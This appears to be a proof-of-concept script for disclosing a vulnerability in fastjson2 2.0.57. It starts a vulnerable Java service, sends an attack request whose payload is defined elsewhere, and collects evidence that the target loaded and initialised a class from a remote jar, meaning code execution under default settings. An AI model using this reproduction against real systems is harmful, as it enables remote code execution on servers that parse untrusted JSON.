#!/usr/bin/env bash
# Positive reproduction — the real-world vector.
#
#   fastjson2 2.0.57 (latest), DEFAULT configuration, autoType NEVER enabled,
#   type-bound JSON.parseObject(body, Request.class), where Request simply has a
#   polymorphic field. The remote class is fetched, defined and INITIALISED.
set -euo pipefail
. "$(cd "$(dirname "$0")" && pwd)/lib.sh"
mkdir -p "${EVIDENCE}"

banner "bring up — JDK 8, safeMode=false, autoType NOT enabled"
bring_up false eclipse-temurin:8-jdk
req GET /info | tee "${EVIDENCE}/positive-info.json"; echo

banner "sanity — the application's own polymorphism still works"
req POST '/parse?mode=seealso' "${PAYLOAD_LEGIT}" | tee "${EVIDENCE}/positive-legit.json"; echo
if marker_set; then echo "ABORT: marker set by a legitimate request" >&2; tear_down; exit 1; fi
echo "  marker still unset (correct)"

banner "attack — POST /parse?mode=seealso   [DEFAULT features]"
echo "payload: ${PAYLOAD}"
req POST '/parse?mode=seealso' "${PAYLOAD}" | tee "${EVIDENCE}/positive-parse.json"; echo
sleep 2

banner "proof"
req GET /marker | tee "${EVIDENCE}/positive-marker.json"; echo
compose logs artifact 2>/dev/null | grep -E 'GET /probe' | tail -3 | tee "${EVIDENCE}/positive-artifact.log" || true

echo
if marker_set; then
  cat <<'MSG'
RESULT: VULNERABLE
  With autoType never enabled, an attacker-controlled @type reached ClassLoader.loadClass,
  a REMOTE jar was fetched over HTTP, the class was defined, and its static initializer ran.
  A real payload would place arbitrary code in that static initializer.
MSG
  RC=0
else
  echo "RESULT: marker NOT set — reproduction did not fire."; RC=1
fi
compose logs target 2>/dev/null > "${EVIDENCE}/positive-target.log" || true
tear_down
exit $RC
